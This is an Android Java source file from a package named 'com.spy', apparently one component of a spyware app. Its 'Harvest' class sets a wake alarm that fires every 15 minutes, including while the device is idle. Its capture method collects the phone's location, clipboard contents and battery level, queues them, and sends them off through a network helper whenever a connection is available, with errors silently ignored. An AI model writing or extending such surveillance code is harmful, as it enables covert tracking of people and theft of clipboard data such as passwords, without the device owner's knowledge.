package com.spy;

import android.app.AlarmManager;
import android.app.PendingIntent;
import android.content.Context;
import android.content.Intent;
import android.os.SystemClock;

public final class Harvest {

    private static final int ID = 9021;

    private Harvest() {}

    public static void arm(Context c) {
        AlarmManager am = (AlarmManager) c.getSystemService(Context.ALARM_SERVICE);
        if (am == null) return;
        PendingIntent pi = PendingIntent.getBroadcast(c, ID,
                new Intent(c, BootReceiver.class).setAction("com.spy.HARVEST"),
                PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
        try {
            am.setAndAllowWhileIdle(AlarmManager.ELAPSED_REALTIME_WAKEUP,
                    SystemClock.elapsedRealtime() + 15 * 60_000L, pi);
        } catch (Exception ignored) {}
    }

    public static void capture(Context c) {
        Outbox.add(c, "loc", Ops.loc());
        Outbox.add(c, "clip", Ops.clip());
        Outbox.add(c, "batt", Ops.batt(c));
        if (Net.live()) Outbox.flush(Net::send);
    }
}